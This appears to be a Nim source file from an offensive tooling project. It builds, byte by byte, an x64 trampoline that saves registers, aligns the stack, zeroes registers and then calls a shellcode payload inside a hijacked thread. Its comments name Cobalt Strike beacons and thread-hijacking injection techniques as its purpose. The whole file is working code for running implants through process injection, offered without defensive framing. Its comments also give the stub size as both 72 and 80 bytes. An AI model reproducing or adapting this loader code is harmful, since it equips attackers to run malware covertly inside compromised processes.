# Context Initialization Trampoline
# Provides clean thread context for shellcode execution in hijacked threads
#
# Problem: Thread hijacking techniques (WTH, Pool Party, Worker Factory) hijack
# existing threads with dirty context (misaligned stack, dirty registers).
# Cobalt Strike beacons and similar payloads expect clean context like
# CreateRemoteThread provides (16-byte aligned stack, shadow space, zeroed registers).
#
# Solution: 72-byte trampoline that initializes clean context before calling payload.

proc buildContextInitStub*(beaconAddr: PVOID): seq[byte] =
  ## Build 80-byte context initialization trampoline
  ## Provides clean thread context for beacons
  ##
  ## Context provided:
  ## - Saves all non-volatile registers (rbx, rbp, rsi, rdi, r12-r15)
  ## - Aligns stack to 16-byte boundary (required for movaps instructions)
  ## - Allocates shadow space (32 bytes per x64 calling convention)
  ## - Zeros all volatile registers (rax, rcx, rdx, r8-r11)
  ## - Calls beacon with clean context
  ## - Restores context on return

  var stub = newSeq[byte](80)
  var i = 0

  # Save non-volatile registers (per x64 calling convention)
  stub[i] = 0x53; i.inc  # push rbx
  stub[i] = 0x55; i.inc  # push rbp
  stub[i] = 0x56; i.inc  # push rsi
  stub[i] = 0x57; i.inc  # push rdi
  stub[i] = 0x41; stub[i+1] = 0x54; i.inc(2)  # push r12
  stub[i] = 0x41; stub[i+1] = 0x55; i.inc(2)  # push r13
  stub[i] = 0x41; stub[i+1] = 0x56; i.inc(2)  # push r14
  stub[i] = 0x41; stub[i+1] = 0x57; i.inc(2)  # push r15

  # Align stack and allocate shadow space
  stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xE5; i.inc(3)  # mov rbp, rsp
  stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xE4; stub[i+3] = 0xF0; i.inc(4)  # and rsp, -0x10
  stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xEC; stub[i+3] = 0x28; i.inc(4)  # sub rsp, 0x28

  # Zero volatile registers (beacon expects clean state)
  stub[i] = 0x48; stub[i+1] = 0x31; stub[i+2] = 0xC0; i.inc(3)  # xor rax, rax
  stub[i] = 0x48; stub[i+1] = 0x31; stub[i+2] = 0xC9; i.inc(3)  # xor rcx, rcx
  stub[i] = 0x48; stub[i+1] = 0x31; stub[i+2] = 0xD2; i.inc(3)  # xor rdx, rdx
  stub[i] = 0x4D; stub[i+1] = 0x31; stub[i+2] = 0xC0; i.inc(3)  # xor r8, r8
  stub[i] = 0x4D; stub[i+1] = 0x31; stub[i+2] = 0xC9; i.inc(3)  # xor r9, r9
  stub[i] = 0x4D; stub[i+1] = 0x31; stub[i+2] = 0xD2; i.inc(3)  # xor r10, r10
  stub[i] = 0x4D; stub[i+1] = 0x31; stub[i+2] = 0xDB; i.inc(3)  # xor r11, r11

  # Call beacon with mov rax, <addr>; call rax pattern
  stub[i] = 0x48; stub[i+1] = 0xB8; i.inc(2)  # mov rax, imm64
  copyMem(addr stub[i], unsafeAddr beaconAddr, 8); i.inc(8)
  stub[i] = 0xFF; stub[i+1] = 0xD0; i.inc(2)  # call rax

  # Restore context
  stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xEC; i.inc(3)  # mov rsp, rbp
  stub[i] = 0x41; stub[i+1] = 0x5F; i.inc(2)  # pop r15
  stub[i] = 0x41; stub[i+1] = 0x5E; i.inc(2)  # pop r14
  stub[i] = 0x41; stub[i+1] = 0x5D; i.inc(2)  # pop r13
  stub[i] = 0x41; stub[i+1] = 0x5C; i.inc(2)  # pop r12
  stub[i] = 0x5F; i.inc  # pop rdi
  stub[i] = 0x5E; i.inc  # pop rsi
  stub[i] = 0x5D; i.inc  # pop rbp
  stub[i] = 0x5B; i.inc  # pop rbx
  stub[i] = 0xC3; i.inc  # ret

  stub.setLen(i)
  return stub
